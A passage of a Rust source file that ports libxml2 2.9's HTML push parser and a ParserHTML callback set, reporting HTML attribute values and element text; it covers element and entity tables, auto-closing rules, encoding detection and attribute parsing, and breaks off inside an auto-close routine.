//! HTML: reports attribute values and element text, all under the key `html`.
//! Port of ParserHTML.cc, and of the parts of libxml2's HTML push parser that
//! decide what its callbacks see.
//!
//! The original is a set of SAX callbacks on libxml2's HTML parser (the one of
//! libxml2 2.9, written for HTML 4). The callbacks are ported as they are. The
//! parser is replaced by a port of its push mode rather than by an HTML crate:
//! the crates implement the HTML5 algorithm, which builds a different tree, and
//! what the original reports depends on the tree libxml2 builds. The pieces
//! that matter:
//!
//! - elements are opened and closed for the document: `html`, `body` and a
//!   `p` around loose text are added, an element is closed by a start tag that
//!   cannot be inside it (the table below) or by the end tag of an element
//!   further out, and whatever is still open is closed at the end;
//! - the value of an element is reported when it closes, so the order of the
//!   reported values follows from where libxml2 closes elements;
//! - text reaches the callback in pieces, each of which is trimmed: it is cut
//!   at character and entity references, and every 1000 bytes;
//! - any problem libxml2 reports makes this parser fail: a tag it does not
//!   know, an end tag without its start tag, `&name` without a semicolon.
//!   What was found up to there has been reported by then.
//!
//! The input is read as UTF-8, as the original tells libxml2 to, until a `meta`
//! element names another encoding. Not ported: encodings other than UTF-8,
//! ISO-8859-1 and Windows-1252; a document that names another one is an error,
//! where libxml2 would go on to convert it with iconv or ICU.
//!
//! This follows libxml2 2.9.14. Up to 2.9.13 a `<` that starts no tag made
//! libxml2 drop the text up to the next `>` and report an error; from 2.9.14
//! on the `<` is text, which is what is done here.

use super::json::KeyStack;
use crate::parser::{Buffered, Parser, Receiver, F_BOTH};

/// At least four bytes are collected before the parse starts; five when one of
/// them is a question mark.
const FIRST_BUFFER_SIZE: usize = 5;
/// libxml2 hands text on in pieces of this size.
const BIG_BUFFER_SIZE: usize = 1000;
/// Longest tag or attribute name; what follows is read as something else.
const MAX_NAME: usize = 100;

/// The elements of HTML 4, sorted. A tag that is not among them is an error.
#[rustfmt::skip]
const ELEMENTS: &[&str] = &[
    "a", "abbr", "acronym", "address", "applet", "area", "b", "base", "basefont", "bdo", "big", "blockquote",
    "body", "br", "button", "caption", "center", "cite", "code", "col", "colgroup", "dd", "del", "dfn", "dir",
    "div", "dl", "dt", "em", "embed", "fieldset", "font", "form", "frame", "frameset", "h1", "h2", "h3", "h4",
    "h5", "h6", "head", "hr", "html", "i", "iframe", "img", "input", "ins", "isindex", "kbd", "label", "legend",
    "li", "link", "map", "menu", "meta", "noframes", "noscript", "object", "ol", "optgroup", "option", "p",
    "param", "pre", "q", "s", "samp", "script", "select", "small", "span", "strike", "strong", "style", "sub",
    "sup", "table", "tbody", "td", "textarea", "tfoot", "th", "thead", "title", "tr", "tt", "u", "ul", "var",
];

/// Elements that have no content and no end tag.
const EMPTY_ELEMENTS: &[&str] = &["area", "base", "basefont", "br", "col", "frame", "hr", "img", "input", "isindex", "link", "meta", "param"];

/// Which open element (first) is closed by which start tag (second), sorted.
#[rustfmt::skip]
const START_CLOSE: &[(&str, &str)] = &[
    ("a","a"), ("a","fieldset"), ("a","table"), ("a","td"), ("a","th"), ("address","dd"), ("address","dl"),
    ("address","dt"), ("address","form"), ("address","li"), ("address","ul"), ("b","center"), ("b","p"),
    ("b","td"), ("b","th"), ("big","p"), ("caption","col"), ("caption","colgroup"), ("caption","tbody"),
    ("caption","tfoot"), ("caption","thead"), ("caption","tr"), ("col","col"), ("col","colgroup"),
    ("col","tbody"), ("col","tfoot"), ("col","thead"), ("col","tr"), ("colgroup","colgroup"),
    ("colgroup","tbody"), ("colgroup","tfoot"), ("colgroup","thead"), ("colgroup","tr"), ("dd","dt"),
    ("dir","dd"), ("dir","dl"), ("dir","dt"), ("dir","form"), ("dir","ul"), ("dl","form"), ("dl","li"),
    ("dt","dd"), ("dt","dl"), ("font","center"), ("font","td"), ("font","th"), ("form","form"), ("h1","fieldset"),
    ("h1","form"), ("h1","li"), ("h1","p"), ("h1","table"), ("h2","fieldset"), ("h2","form"), ("h2","li"),
    ("h2","p"), ("h2","table"), ("h3","fieldset"), ("h3","form"), ("h3","li"), ("h3","p"), ("h3","table"),
    ("h4","fieldset"), ("h4","form"), ("h4","li"), ("h4","p"), ("h4","table"), ("h5","fieldset"), ("h5","form"),
    ("h5","li"), ("h5","p"), ("h5","table"), ("h6","fieldset"), ("h6","form"), ("h6","li"), ("h6","p"),
    ("h6","table"), ("head","a"), ("head","abbr"), ("head","acronym"), ("head","address"), ("head","b"),
    ("head","bdo"), ("head","big"), ("head","blockquote"), ("head","body"), ("head","br"), ("head","center"),
    ("head","cite"), ("head","code"), ("head","dd"), ("head","dfn"), ("head","dir"), ("head","div"),
    ("head","dl"), ("head","dt"), ("head","em"), ("head","fieldset"), ("head","font"), ("head","form"),
    ("head","frameset"), ("head","h1"), ("head","h2"), ("head","h3"), ("head","h4"), ("head","h5"), ("head","h6"),
    ("head","hr"), ("head","i"), ("head","iframe"), ("head","img"), ("head","kbd"), ("head","li"),
    ("head","listing"), ("head","map"), ("head","menu"), ("head","ol"), ("head","p"), ("head","pre"),
    ("head","q"), ("head","s"), ("head","samp"), ("head","small"), ("head","span"), ("head","strike"),
    ("head","strong"), ("head","sub"), ("head","sup"), ("head","table"), ("head","tt"), ("head","u"),
    ("head","ul"), ("head","var"), ("head","xmp"), ("hr","form"), ("i","center"), ("i","p"), ("i","td"),
    ("i","th"), ("legend","fieldset"), ("li","li"), ("link","body"), ("link","frameset"), ("listing","dd"),
    ("listing","dl"), ("listing","dt"), ("listing","fieldset"), ("listing","form"), ("listing","li"),
    ("listing","table"), ("listing","ul"), ("menu","dd"), ("menu","dl"), ("menu","dt"), ("menu","form"),
    ("menu","ul"), ("ol","form"), ("ol","ul"), ("option","optgroup"), ("option","option"), ("p","address"),
    ("p","blockquote"), ("p","body"), ("p","caption"), ("p","center"), ("p","col"), ("p","colgroup"), ("p","dd"),
    ("p","dir"), ("p","div"), ("p","dl"), ("p","dt"), ("p","fieldset"), ("p","form"), ("p","frameset"),
    ("p","h1"), ("p","h2"), ("p","h3"), ("p","h4"), ("p","h5"), ("p","h6"), ("p","head"), ("p","hr"), ("p","li"),
    ("p","listing"), ("p","menu"), ("p","ol"), ("p","p"), ("p","pre"), ("p","table"), ("p","tbody"), ("p","td"),
    ("p","tfoot"), ("p","th"), ("p","title"), ("p","tr"), ("p","ul"), ("p","xmp"), ("pre","dd"), ("pre","dl"),
    ("pre","dt"), ("pre","fieldset"), ("pre","form"), ("pre","li"), ("pre","table"), ("pre","ul"), ("s","p"),
    ("script","noscript"), ("small","p"), ("span","td"), ("span","th"), ("strike","p"), ("style","body"),
    ("style","frameset"), ("tbody","tbody"), ("tbody","tfoot"), ("td","tbody"), ("td","td"), ("td","tfoot"),
    ("td","th"), ("td","tr"), ("tfoot","tbody"), ("th","tbody"), ("th","td"), ("th","tfoot"), ("th","th"),
    ("th","tr"), ("thead","tbody"), ("thead","tfoot"), ("title","body"), ("title","frameset"), ("tr","tbody"),
    ("tr","tfoot"), ("tr","tr"), ("tt","p"), ("u","p"), ("u","td"), ("u","th"), ("ul","address"), ("ul","form"),
    ("ul","menu"), ("ul","ol"), ("ul","pre"), ("xmp","dd"), ("xmp","dl"), ("xmp","dt"), ("xmp","fieldset"),
    ("xmp","form"), ("xmp","li"), ("xmp","table"), ("xmp","ul"),
];

/// The named character references of HTML 4 and their code points.
#[rustfmt::skip]
const ENTITIES: &[(&str, u32)] = &[
    ("quot",34), ("amp",38), ("apos",39), ("lt",60), ("gt",62), ("nbsp",160), ("iexcl",161), ("cent",162),
    ("pound",163), ("curren",164), ("yen",165), ("brvbar",166), ("sect",167), ("uml",168), ("copy",169),
    ("ordf",170), ("laquo",171), ("not",172), ("shy",173), ("reg",174), ("macr",175), ("deg",176), ("plusmn",177),
    ("sup2",178), ("sup3",179), ("acute",180), ("micro",181), ("para",182), ("middot",183), ("cedil",184),
    ("sup1",185), ("ordm",186), ("raquo",187), ("frac14",188), ("frac12",189), ("frac34",190), ("iquest",191),
    ("Agrave",192), ("Aacute",193), ("Acirc",194), ("Atilde",195), ("Auml",196), ("Aring",197), ("AElig",198),
    ("Ccedil",199), ("Egrave",200), ("Eacute",201), ("Ecirc",202), ("Euml",203), ("Igrave",204), ("Iacute",205),
    ("Icirc",206), ("Iuml",207), ("ETH",208), ("Ntilde",209), ("Ograve",210), ("Oacute",211), ("Ocirc",212),
    ("Otilde",213), ("Ouml",214), ("times",215), ("Oslash",216), ("Ugrave",217), ("Uacute",218), ("Ucirc",219),
    ("Uuml",220), ("Yacute",221), ("THORN",222), ("szlig",223), ("agrave",224), ("aacute",225), ("acirc",226),
    ("atilde",227), ("auml",228), ("aring",229), ("aelig",230), ("ccedil",231), ("egrave",232), ("eacute",233),
    ("ecirc",234), ("euml",235), ("igrave",236), ("iacute",237), ("icirc",238), ("iuml",239), ("eth",240),
    ("ntilde",241), ("ograve",242), ("oacute",243), ("ocirc",244), ("otilde",245), ("ouml",246), ("divide",247),
    ("oslash",248), ("ugrave",249), ("uacute",250), ("ucirc",251), ("uuml",252), ("yacute",253), ("thorn",254),
    ("yuml",255), ("OElig",338), ("oelig",339), ("Scaron",352), ("scaron",353), ("Yuml",376), ("fnof",402),
    ("circ",710), ("tilde",732), ("Alpha",913), ("Beta",914), ("Gamma",915), ("Delta",916), ("Epsilon",917),
    ("Zeta",918), ("Eta",919), ("Theta",920), ("Iota",921), ("Kappa",922), ("Lambda",923), ("Mu",924), ("Nu",925),
    ("Xi",926), ("Omicron",927), ("Pi",928), ("Rho",929), ("Sigma",931), ("Tau",932), ("Upsilon",933),
    ("Phi",934), ("Chi",935), ("Psi",936), ("Omega",937), ("alpha",945), ("beta",946), ("gamma",947),
    ("delta",948), ("epsilon",949), ("zeta",950), ("eta",951), ("theta",952), ("iota",953), ("kappa",954),
    ("lambda",955), ("mu",956), ("nu",957), ("xi",958), ("omicron",959), ("pi",960), ("rho",961), ("sigmaf",962),
    ("sigma",963), ("tau",964), ("upsilon",965), ("phi",966), ("chi",967), ("psi",968), ("omega",969),
    ("thetasym",977), ("upsih",978), ("piv",982), ("ensp",8194), ("emsp",8195), ("thinsp",8201), ("zwnj",8204),
    ("zwj",8205), ("lrm",8206), ("rlm",8207), ("ndash",8211), ("mdash",8212), ("lsquo",8216), ("rsquo",8217),
    ("sbquo",8218), ("ldquo",8220), ("rdquo",8221), ("bdquo",8222), ("dagger",8224), ("Dagger",8225),
    ("bull",8226), ("hellip",8230), ("permil",8240), ("prime",8242), ("Prime",8243), ("lsaquo",8249),
    ("rsaquo",8250), ("oline",8254), ("frasl",8260), ("euro",8364), ("image",8465), ("weierp",8472),
    ("real",8476), ("trade",8482), ("alefsym",8501), ("larr",8592), ("uarr",8593), ("rarr",8594), ("darr",8595),
    ("harr",8596), ("crarr",8629), ("lArr",8656), ("uArr",8657), ("rArr",8658), ("dArr",8659), ("hArr",8660),
    ("forall",8704), ("part",8706), ("exist",8707), ("empty",8709), ("nabla",8711), ("isin",8712), ("notin",8713),
    ("ni",8715), ("prod",8719), ("sum",8721), ("minus",8722), ("lowast",8727), ("radic",8730), ("prop",8733),
    ("infin",8734), ("ang",8736), ("and",8743), ("or",8744), ("cap",8745), ("cup",8746), ("int",8747),
    ("there4",8756), ("sim",8764), ("cong",8773), ("asymp",8776), ("ne",8800), ("equiv",8801), ("le",8804),
    ("ge",8805), ("sub",8834), ("sup",8835), ("nsub",8836), ("sube",8838), ("supe",8839), ("oplus",8853),
    ("otimes",8855), ("perp",8869), ("sdot",8901), ("lceil",8968), ("rceil",8969), ("lfloor",8970),
    ("rfloor",8971), ("lang",9001), ("rang",9002), ("loz",9674), ("spades",9824), ("clubs",9827), ("hearts",9829),
    ("diams",9830),
];

fn is_space(c: u8) -> bool {
    matches!(c, b' ' | b'\t' | b'\n' | 0x0b | 0x0c | b'\r')
}

fn trim(text: &[u8]) -> &[u8] {
    let start = text.iter().position(|&c| !is_space(c)).unwrap_or(text.len());
    let end = text.iter().rposition(|&c| !is_space(c)).map_or(start, |last| last + 1);
    &text[start..end]
}

/// What is known about an element that is still open.
#[derive(Default)]
struct ElemTrackInfo {
    value: Vec<u8>,
    has_children: bool,
}

/// The SAX callbacks of the original and the state they share.
struct Handlers {
    receiver: Buffered,
    key: KeyStack,
    elem_track_stack: Vec<ElemTrackInfo>,
    /// The receiver refused a pair.
    failed: bool,
    parser_depth: usize,
}

type Attributes = Vec<(Vec<u8>, Option<Vec<u8>>)>;

impl Handlers {
    /// Every pair goes out under the first subkey, which is `html`: the names
    /// of elements and attributes are pushed on the key but never reported.
    fn on_start_element(&mut self, localname: &[u8], attributes: &Attributes, receiver: &mut dyn Receiver) {
        self.key.push(localname);
        for (name, value) in attributes {
            // the original reads the value as a C string
            let value = value.as_deref().unwrap_or_default();
            let value = &value[..value.iter().position(|&c| c == 0).unwrap_or(value.len())];
            self.key.push(name);
            if self.receiver.on_kv(self.key.first(), value, F_BOTH, self.parser_depth, receiver) != 0 {
                self.failed = true;
            }
            self.key.pop();
        }
        if let Some(parent) = self.elem_track_stack.last_mut() {
            parent.has_children = true;
        }
        self.elem_track_stack.push(ElemTrackInfo::default());
    }

    fn on_end_element(&mut self, receiver: &mut dyn Receiver) {
        let Some(elem) = self.elem_track_stack.pop() else { return };
        // An element that only wraps other elements is not reported. One with
        // text, or with nothing in it at all, is.
        let is_wrapper = elem.has_children && elem.value.is_empty();
        if !is_wrapper {
            if self.receiver.on_key(self.key.first()) != 0 {
                self.failed = true;
            }
            if self.receiver.on_value(&elem.value, receiver) != 0 {
                self.failed = true;
            }
            if self.receiver.on_kv_done(receiver) != 0 {
                self.failed = true;
            }
        }
        self.key.pop();
    }

    /// Each piece of text is trimmed on its own before it is added to the value
    /// of the element, so that line breaks around tags do not end up in it.
    fn on_characters(&mut self, text: &[u8]) {
        if let Some(elem) = self.elem_track_stack.last_mut() {
            elem.value.extend_from_slice(trim(text));
        }
    }
}

/// Where libxml2's HTML push parser is in the document.
#[derive(Clone, Copy, PartialEq)]
enum InState {
    Start,
    Misc,
    Prolog,
    Content,
    StartTag,
    EndTag,
    /// After the last element was closed.
    Epilog,
    Eof,
}

fn is_blank(c: u8) -> bool {
    matches!(c, b' ' | b'\t' | b'\n' | b'\r')
}

/// A character that libxml2 allows in a document.
fn is_char(c: u32) -> bool {
    matches!(c, 0x9 | 0xa | 0xd | 0x20..=0xd7ff | 0xe000..=0xfffd | 0x10000..=0x10ffff)
}

/// A character above ASCII that a name may start with.
fn is_wide_name_start(c: u32) -> bool {
    matches!(c, 0xc0..=0xd6 | 0xd8..=0xf6 | 0xf8..=0x2ff | 0x370..=0x37d | 0x37f..=0x1fff | 0x200c..=0x200d | 0x2070..=0x218f | 0x2c00..=0x2fef | 0x3001..=0xd7ff | 0xf900..=0xfdcf | 0xfdf0..=0xfffd)
}

/// A character above ASCII that a name may go on with, but not start with.
fn is_wide_name_more(c: u32) -> bool {
    matches!(c, 0xb7 | 0x300..=0x36f | 0x203f..=0x2040)
}

fn is_pubid_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || b" \r\n-'()+,./:=?;!*#@$_%".contains(&c)
}

/// How much weight an end tag has: it closes the elements inside the one it
/// names only if none of them weighs more.
fn end_priority(name: &[u8]) -> u32 {
    match name {
        b"div" => 150,
        b"td" | b"th" => 160,
        b"tr" => 170,
        b"thead" | b"tbody" | b"tfoot" => 180,
        b"table" => 190,
        b"head" | b"body" => 200,
        b"html" => 220,
        _ => 100,
    }
}

fn is_known_element(name: &[u8]) -> bool {
    ELEMENTS.binary_search_by(|known| known.as_bytes().cmp(name)).is_ok()
}

fn is_empty_element(name: &[u8]) -> bool {
    EMPTY_ELEMENTS.iter().any(|empty| empty.as_bytes() == name)
}

/// A start tag `new` closes the open element `old`.
fn closes(new: &[u8], old: &[u8]) -> bool {
    START_CLOSE.binary_search_by(|(o, n)| o.as_bytes().cmp(old).then_with(|| n.as_bytes().cmp(new))).is_ok()
}

fn entity_lookup(name: &[u8]) -> Option<u32> {
    ENTITIES.iter().find(|(known, _)| known.as_bytes() == name).map(|&(_, value)| value)
}

/// UTF-8 the way libxml2 writes it here: any value gets as many bytes as its
/// size asks for, with no check that it is a character.
fn push_utf8(out: &mut Vec<u8>, c: u32) {
    let (first, mut bits) = match c {
        0..=0x7f => (c as u8, -6),
        0x80..=0x7ff => (((c >> 6) & 0x1f) as u8 | 0xc0, 0),
        0x800..=0xffff => (((c >> 12) & 0x0f) as u8 | 0xe0, 6),
        _ => (((c >> 18) & 0x07) as u8 | 0xf0, 12),
    };
    out.push(first);
    while bits >= 0 {
        out.push(((c >> bits) & 0x3f) as u8 | 0x80);
        bits -= 6;
    }
}

/// What the input is converted from on its way in.
#[derive(Clone, Copy, PartialEq)]
enum Encoder {
    /// Nothing: the input is read as UTF-8.
    None,
    Latin1,
    Windows1252,
}

/// What the bytes 0x80 to 0x9f stand for in Windows-1252; the rest of it is
/// ISO-8859-1. The five bytes it leaves undefined stand for themselves.
const WINDOWS_1252_HIGH: [u16; 32] = [
    0x20ac, 0x81, 0x201a, 0x192, 0x201e, 0x2026, 0x2020, 0x2021, 0x2c6, 0x2030, 0x160, 0x2039, 0x152, 0x8d, 0x17d, 0x8f, 0x90, 0x2018, 0x2019, 0x201c, 0x201d,
    0x2022, 0x2013, 0x2014, 0x2dc, 0x2122, 0x161, 0x203a, 0x153, 0x9d, 0x17e, 0x178,
];

/// The stand-in for libxml2's HTML push parser: takes the document in pieces
/// and calls the handlers for what it finds.
struct Sax {
    /// Bytes that arrived and were not read yet.
    input: Vec<u8>,
    cur: usize,
    instate: InState,
    /// The open elements, outermost first.
    names: Vec<Vec<u8>>,
    /// A `head` was opened; no second one is added for elements that belong in it.
    seen_head: bool,
    /// A `body` was opened; no second one is added.
    seen_body: bool,
    /// How many misplaced `html`, `head` and `body` start tags were dropped.
    /// Their end tags are dropped too.
    depth: usize,
    /// Where the last search for the end of something stopped, so that the
    /// next one goes on from there, and whether it stopped inside a quoted
    /// attribute value.
    check_index: usize,
    in_value: bool,
    /// What the input is converted from. Set by a `meta` element that names
    /// an encoding, or to Latin-1 once the input turns out not to be UTF-8.
    encoder: Encoder,
    /// An encoding was named, whether it is known or not; a second `meta`
    /// element does not change it.
    encoding_named: bool,
    /// A byte that is not UTF-8 was stepped over, not read: the next
    /// character above ASCII that is read makes the input Latin-1.
    suspect: bool,
    /// libxml2's error number is set: every later call reports failure.
    errno: bool,
    /// An error was raised, which is what makes the original give up.
    last_error: bool,
}

impl Sax {
    fn new(first: &[u8]) -> Self {
        Self {
            input: first.to_vec(),
            cur: 0,
            instate: InState::Start,
            names: Vec::new(),
            seen_head: false,
            seen_body: false,
            depth: 0,
            check_index: 0,
            in_value: false,
            encoder: Encoder::None,
            encoding_named: false,
            suspect: false,
            errno: false,
            last_error: false,
        }
    }

    fn at(&self, index: usize) -> u8 {
        self.input.get(index).copied().unwrap_or(0)
    }

    /// The byte that is read next; zero at the end of what arrived.
    fn raw(&self) -> u8 {
        self.at(self.cur)
    }

    fn nxt(&self, ahead: usize) -> u8 {
        self.at(self.cur + ahead)
    }

    fn avail(&self) -> usize {
        self.input.len().saturating_sub(self.cur)
    }

    fn rest(&self) -> &[u8] {
        &self.input[self.cur.min(self.input.len())..]
    }

    fn starts_with(&self, text: &[u8]) -> bool {
        self.rest().starts_with(text)
    }

    fn starts_with_doctype(&self) -> bool {
        self.rest().len() >= 9 && self.rest()[..9].eq_ignore_ascii_case(b"<!DOCTYPE")
    }

    fn err(&mut self) {
        self.errno = true;
        self.last_error = true;
    }

    fn name(&self) -> Option<&[u8]> {
        self.names.last().map(Vec::as_slice)
    }

    fn name_is(&self, name: &[u8]) -> bool {
        self.name() == Some(name)
    }

    fn name_push(&mut self, name: &[u8]) {
        match name {
            b"head" => self.seen_head = true,
            b"body" => {
                self.seen_head = true;
                self.seen_body = true;
            }
            _ => {}
        }
        self.names.push(name.to_vec());
    }

    /// Steps over one byte, but not past the end.
    fn next(&mut self) {
        if self.cur < self.input.len() {
            self.cur += 1;
        }
    }

    /// Steps over one character: the bytes of a UTF-8 sequence if they are
    /// one, a single byte otherwise.
    fn next_char(&mut self) {
        if self.suspect {
            // read as single bytes until the next character is looked at
            return self.next();
        }
        let c = self.raw();
        let continues = |index: usize| self.at(self.cur + index) & 0xc0 == 0x80;
        let len = if c < 0x80 {
            1
        } else if c == 0xc0 || !continues(1) {
            0
        } else if c & 0xe0 != 0xe0 {
            2
        } else if !continues(2) {
            0
        } else if c & 0xf0 != 0xf0 {
            3
        } else if c & 0xf8 == 0xf0 && continues(3) {
            4
        } else {
            0
        };
        if len == 0 {
            self.err();
            self.suspect = true;
        }
        self.cur = (self.cur + len.max(1)).min(self.input.len());
    }

    /// Adds input, converting it if it is not read as UTF-8.
    fn append(&mut self, data: &[u8]) {
        if self.encoder == Encoder::None {
            return self.input.extend_from_slice(data);
        }
        for &c in data {
            let code = match c {
                0x80..=0x9f if self.encoder == Encoder::Windows1252 => u32::from(WINDOWS_1252_HIGH[usize::from(c) - 0x80]),
                _ => u32::from(c),
            };
            push_utf8(&mut self.input, code);
        }
    }

    /// What was not read yet is converted, and so is all that arrives later.
    fn switch_encoding(&mut self, encoder: Encoder) {
        let tail = self.input.split_off(self.cur.min(self.input.len()));
        self.encoder = encoder;
        self.append(&tail);
    }

    /// A `meta` element can name the encoding of the document, as `charset`
    /// or in the `content` that goes with `http-equiv="Content-Type"`.
    fn check_meta(&mut self, attributes: &Attributes) {
        let mut http = false;
        let mut content = None;
        for (name, value) in attributes {
            let Some(value) = value else { continue };
            let value = &value[..value.iter().position(|&c| c == 0).unwrap_or(value.len())];
            if name == b"http-equiv" && value.eq_ignore_ascii_case(b"Content-Type") {
                http = true;
            } else if name == b"charset" {
                self.check_encoding(value);
            } else if name == b"content" {
                content = Some(value);
            }
        }
        let Some(content) = content.filter(|_| http) else { return };
        let find_ignore_case = |needle: &[u8]| content.windows(needle.len()).position(|window| window.eq_ignore_ascii_case(needle));
        let Some(mut at) = find_ignore_case(b"charset").map(|at| at + 7) else { return };
        if content.get(at).is_some_and(|&c| is_blank(c)) {
            // libxml2 then takes the first `=` of the whole value
            match find_ignore_case(b"=") {
                Some(equals) => at = equals,
                None => return,
            }
        }
        if content.get(at) == Some(&b'=') {
            self.check_encoding(&content[at + 1..]);
        }
    }

    /// The first encoding that is named counts. One that this port cannot
    /// convert is an error, as one that libxml2 does not know is there.
    fn check_encoding(&mut self, name: &[u8]) {
        if self.encoding_named {
            return;
        }
        self.encoding_named = true;
        let start = name.iter().position(|&c| c != b' ' && c != b'\t').unwrap_or(name.len());
        // the converter library compares names without their punctuation
        let plain: Vec<u8> = name[start..].iter().filter(|c| c.is_ascii_alphanumeric()).map(u8::to_ascii_lowercase).collect();
        match plain.as_slice() {
            b"utf8" => {}
            b"iso88591" | b"isolatin1" | b"latin1" | b"l1" | b"cp819" | b"ibm819" | b"csisolatin1" | b"isoir100" if self.encoder == Encoder::None => self.switch_encoding(Encoder::Latin1),
            b"windows1252" | b"cp1252" if self.encoder == Encoder::None => self.switch_encoding(Encoder::Windows1252),
            _ => self.err(),
        }
    }

    fn skip_blanks(&mut self) {
        while self.cur < self.input.len() && is_blank(self.raw()) {
            self.cur += 1;
        }
    }

    /// The character at the read position and its length in bytes. Zero stands
    /// for the end of the input. Bytes that are not UTF-8 are an error and are
    /// read one by one; a zero byte is an error and is read as a space.
    fn current_char(&mut self) -> (u32, usize) {
        if self.instate == InState::Eof {
            return (0, 0);
        }
        let mut c = self.raw();
        if c < 0x80 {
            if c == 0 && self.cur < self.input.len() {
                self.err();
                return (u32::from(b' '), 1);
            }
            return (u32::from(c), 1);
        }
        if self.suspect {
            self.suspect = false;
            if self.encoder == Encoder::None {
                self.switch_encoding(Encoder::Latin1);
                c = self.raw();
            }
        }
        let len = match c {
            0xc0..=0xdf => 2,
            0xe0..=0xef => 3,
            0xf0..=0xf7 => 4,
            _ => 0,
        };
        let continues = |index: usize| self.at(self.cur + index) & 0xc0 == 0x80;
        let mut val = 0;
        if len != 0 && (1..len).all(continues) {
            val = u32::from(c) & (0xff >> (len + 1));
            for index in 1..len {
                val = (val << 6) | (u32::from(self.at(self.cur + index)) & 0x3f);
            }
        }
        // also when more bytes were used than the value needs
        if val < [0, 0, 0x80, 0x800, 0x10000][len] || len == 0 {
            self.err();
            if self.encoder == Encoder::None {
                // libxml2 takes the rest of the input, this byte included,
                // for Latin-1 and converts it
                self.switch_encoding(Encoder::Latin1);
            }
            return (u32::from(self.raw()), 1);
        }
        if !is_char(val) {
            self.err();
        }
        (val, len)
    }

    /// A tag or attribute name, in lower case.
    fn parse_html_name(&mut self) -> Option<Vec<u8>> {
        let c = self.raw();
        if !c.is_ascii_alphabetic() && !matches!(c, b'_' | b':' | b'.') {
            return None;
        }
        let mut name = Vec::new();
        while name.len() < MAX_NAME && (self.raw().is_ascii_alphanumeric() || matches!(self.raw(), b':' | b'-' | b'_' | b'.')) {
            name.push(self.raw().to_ascii_lowercase());
            self.cur += 1;
        }
        Some(name)
    }

    /// The name of an entity, a processing instruction or a document type. A
    /// name that runs up to the end of the input is not taken for one.
    fn parse_name(&mut self) -> Option<Vec<u8>> {
        let c = self.raw();
        if c.is_ascii_alphabetic() || matches!(c, b'_' | b':') {
            let mut end = self.cur + 1;
            while self.at(end).is_ascii_alphanumeric() || matches!(self.at(end), b'_' | b'-' | b':' | b'.') {
                end += 1;
            }
            if end == self.input.len() {
                return None;
            }
            if matches!(self.at(end), 1..=0x7f) {
                let name = self.input[self.cur..end].to_vec();
                self.cur = end;
                return Some(name);
            }
        }
        self.parse_name_complex()
    }

    /// A name with characters above ASCII in it. If one of them shows that
    /// the input is not UTF-8, libxml2 converts what is left and starts the
    /// name again from where it stands, which loses the start of the name.
    fn parse_name_complex(&mut self) -> Option<Vec<u8>> {
        let ascii = |c: u32, more: &[u8]| u8::try_from(c).is_ok_and(|c| c.is_ascii_alphabetic() || more.contains(&c));
        loop {
            let start = self.cur;
            let encoder = self.encoder;
            let (mut c, mut len) = self.current_char();
            if !(ascii(c, b"_:") || is_wide_name_start(c)) {
                return None;
            }
            while ascii(c, b"_:.-0123456789") || is_wide_name_start(c) || is_wide_name_more(c) {
                self.cur += len;
                (c, len) = self.current_char();
                if self.encoder != encoder {
                    break;
                }
            }
            if self.encoder == encoder {
                return Some(self.input[start..self.cur].to_vec());
            }
        }
    }

    /// `&#N;` or `&#xN;`. A missing semicolon is an error, but the number counts.
    fn parse_char_ref(&mut self) -> u32 {
        let mut val: u32 = 0;
        let hex = matches!(self.nxt(2), b'x' | b'X');
        self.cur += if hex { 3 } else { 2 };
        while self.raw() != b';' {
            let c = self.raw();
            let digit = match c {
                b'0'..=b'9' => u32::from(c - b'0'),
                b'a'..=b'f' if hex => u32::from(c - b'a') + 10,
                b'A'..=b'F' if hex => u32::from(c - b'A') + 10,
                _ => {
                    self.err();
                    break;
                }
            };
            if val < 0x110000 {
                val = val * if hex { 16 } else { 10 } + digit;
            }
            self.cur += 1;
        }
        if self.raw() == b';' {
            self.cur += 1;
        }
        if is_char(val) {
            return val;
        }
        self.err();
        0
    }

    /// `&name;`. Returns the name, and its code point if it is a known entity
    /// that ends with a semicolon. The semicolon of an unknown one is not read.
    fn parse_entity_ref(&mut self) -> (Option<u32>, Option<Vec<u8>>) {
        self.cur += 1;
        let Some(name) = self.parse_name() else {
            self.err();
            return (None, None);
        };
        if self.raw() != b';' {
            self.err();
            return (None, Some(name));
        }
        let entity = entity_lookup(&name);
        if entity.is_some() {
            self.cur += 1;
        }
        (entity, Some(name))
    }

    /// An attribute value up to `stop`, or up to a blank or `>` when `stop` is
    /// zero, with references resolved.
    fn parse_html_attribute(&mut self, stop: u8) -> Vec<u8> {
        let mut out = Vec::new();
        while self.raw() != 0 && self.raw() != stop {
            if stop == 0 && (self.raw() == b'>' || is_blank(self.raw())) {
                break;
            }
            if self.raw() != b'&' {
                // a byte that is not UTF-8 is taken for Latin-1 here
                let (c, _) = self.current_char();
                push_utf8(&mut out, c);
                self.next_char();
            } else if self.nxt(1) == b'#' {
                let c = self.parse_char_ref();
                push_utf8(&mut out, c);
            } else {
                match self.parse_entity_ref() {
                    (_, None) => out.push(b'&'),
                    (None, Some(name)) => {
                        out.push(b'&');
                        out.extend_from_slice(&name);
                    }
                    (Some(value), _) => push_utf8(&mut out, value),
                }
            }
        }
        out
    }

    fn parse_att_value(&mut self) -> Vec<u8> {
        let quote = self.raw();
        if quote != b'"' && quote != b'\'' {
            return self.parse_html_attribute(0);
        }
        self.cur += 1;
        let value = self.parse_html_attribute(quote);
        if self.raw() == quote {
            self.cur += 1;
        } else {
            self.err();
        }
        value
    }

    /// `name`, `name=value`, `name="value"`.
    fn parse_attribute(&mut self) -> Option<(Vec<u8>, Option<Vec<u8>>)> {
        let Some(name) = self.parse_html_name() else {
            self.err();
            return None;
        };
        self.skip_blanks();
        let mut value = None;
        if self.raw() == b'=' {
            self.cur += 1;
            self.skip_blanks();
            value = Some(self.parse_att_value());
        }
        Some((name, value))
    }

    fn end_element(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        handlers.on_end_element(receiver);
        self.names.pop();
    }

    /// Closes the open elements that the start tag `newtag` cannot be inside.
    fn auto_close(&mut self, newtag: &[u8], handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        while self.name().is_some_and(|open| closes(newtag, open)) {
            self.end_element(handlers, receiver);
        }
    }

    /// Closes everything that is still open.
    fn auto_close_on_end(&mut self, handlers: &mut Handlers, receiver: &mut dyn Receiver) {
        while !self.names.is_empty() {
            self.end_element(handlers, receiver);
        }
    }

    /// An end tag for `newtag` closes the elements opened inside it, unless
    /// one of them weighs more than it does.
    fn auto_close_on_close(&mut self, newtag: &[u8], handlers: &mut Handlers, receiver: &mut dyn Receiver) {
